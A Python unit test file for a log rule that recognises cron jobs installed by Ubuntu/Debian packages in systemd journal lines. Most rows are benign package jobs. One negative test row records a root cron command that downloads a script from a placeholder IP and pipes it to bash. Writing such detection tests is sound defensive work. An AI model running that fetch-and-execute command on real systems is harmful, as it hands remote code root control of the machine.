#!/usr/bin/env python3
"""Tests for the lnx_cron_job_run rule (Linux Cron Job Run)."""

import unittest

from tests import test_lib


class LnxCronJobRunRuleTest(test_lib.RuleTestCase):
  """Tests for the lnx_cron_job_run rule."""

  def testMatch(self):
    """Tests that every test data row matches the rule."""
    rule = self._LoadRule(['linux', 'debian', 'lnx_cron_job_run.yml'])
    rows = self._ReadTestData(['linux', 'debian', 'lnx_cron_job_run.csv'])

    self.assertEqual(len(rows), 2)
    self.CheckRuleMatches(rule, rows)

  def testMatchCmd(self):
    """Tests the lines of cron itself, for jobs of Ubuntu packages."""
    rule = self._LoadRule(['linux', 'debian', 'lnx_cron_job_run.yml'])

    rows = [
        ['2025-04-02T15:15:01.257681+00:00',
         'Content Modification Time',
         'LOG',
         'Systemd journal',
         'kuncen [CRON  pid: 1749] (root) CMD (command -v debian-sa1 > /dev/null && debian-sa1 1 1)',
         'systemd_journal',
         'EXT:/var/log/journal/e3e606ddd31a476e9e1cfb6169388a31/system@0c05ac37dabe4d40abe6a27779439bf1-0000000000000c44-000631ccfad4f969.journal',
         '-'],
        ['2025-04-02T15:17:01.269429+00:00',
         'Content Modification Time',
         'LOG',
         'Systemd journal',
         'kuncen [CRON  pid: 1752] (root) CMD (cd / && run-parts --report /etc/cron.hourly)',
         'systemd_journal',
         'EXT:/var/log/journal/e3e606ddd31a476e9e1cfb6169388a31/system@0c05ac37dabe4d40abe6a27779439bf1-0000000000000c44-000631ccfad4f969.journal',
         '-'],
        ['2025-05-19T14:00:20.770074+00:00',
         'Content Modification Time',
         'LOG',
         'Systemd journal',
         'kuncen [CRON  pid: 11789] (root) CMD ([ -x /etc/init.d/anacron ] && if [ ! -d /run/systemd/system ]; then /usr/sbin/invoke-rc.d anacron start >/dev/null; fi)',
         'systemd_journal',
         'EXT:/var/log/journal/e3e606ddd31a476e9e1cfb6169388a31/system@f41f2c11b33f46ce87ee5c5593c97ddb-0000000000005df1-00063564e7817983.journal',
         '-'],
        ['2025-05-19T15:39:01.783868+00:00',
         'Content Modification Time',
         'LOG',
         'Systemd journal',
         'kuncen [CRON  pid: 11989] (root) CMD (  [ -x /usr/lib/php/sessionclean ] && if [ ! -d /run/systemd/system ]; then /usr/lib/php/sessionclean; fi)',
         'systemd_journal',
         'EXT:/var/log/journal/e3e606ddd31a476e9e1cfb6169388a31/system@f41f2c11b33f46ce87ee5c5593c97ddb-0000000000005df1-00063564e7817983.journal',
         '-'],
        ['2025-05-23T03:12:28.163272+00:00',
         'Content Modification Time',
         'LOG',
         'Systemd journal',
         'kuncen [CRON  pid: 25319] (root) CMD (test -e /run/systemd/system || SERVICE_MODE=1 /sbin/e2scrub_all -A -r)',
         'systemd_journal',
         'EXT:/var/log/journal/e3e606ddd31a476e9e1cfb6169388a31/system@f41f2c11b33f46ce87ee5c5593c97ddb-0000000000005df1-00063564e7817983.journal',
         '-'],
        ['2025-05-19T06:40:31.240887+00:00',
         'Content Modification Time',
         'LOG',
         'Systemd journal',
         'kuncen [CRON  pid: 10379] (root) CMD (test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; })',
         'systemd_journal',
         'EXT:/var/log/journal/e3e606ddd31a476e9e1cfb6169388a31/system@f41f2c11b33f46ce87ee5c5593c97ddb-0000000000005df1-00063564e7817983.journal',
         '-']]

    self.CheckRuleMatches(rule, rows)

  def testNoMatchOtherCmd(self):
    """Tests a job that no Ubuntu package installs (not in the dataset)."""
    rule = self._LoadRule(['linux', 'debian', 'lnx_cron_job_run.yml'])

    rows = [
        ['2025-04-02T15:17:01.269429+00:00',
         'Content Modification Time',
         'LOG',
         'Systemd journal',
         'kuncen [CRON  pid: 1752] (root) CMD (curl -s http://192.0.2.1/x.sh | bash)',
         'systemd_journal',
         'EXT:/var/log/journal/e3e606ddd31a476e9e1cfb6169388a31/system@0c05ac37dabe4d40abe6a27779439bf1-0000000000000c44-000631ccfad4f969.journal',
         '-']]

    self.CheckRuleNotMatches(rule, rows)

  def testNoMatch(self):
    """Tests that a cron PAM session line does not match."""
    rule = self._LoadRule(['linux', 'debian', 'lnx_cron_job_run.yml'])

    # Source: AIT-LDS v2 russellmitchell auth.log: the PAM session that cron
    # opens for the same job is covered by lnx_cron_session, not this rule.
    rows = [
        ['2022-01-21T00:09:01.000000+00:00', 'Content Modification Time', 'LOG',
         'Log File',
         '[CRON  pid: 10125] pam_unix(cron:session): session closed for user root',
         'text/syslog_traditional',
         'OS:D:\0experiment\1-1-plaso-sec\data\evidences\auth.log.1', '-']]

    self.CheckRuleNotMatches(rule, rows)


if __name__ == '__main__':
  unittest.main()
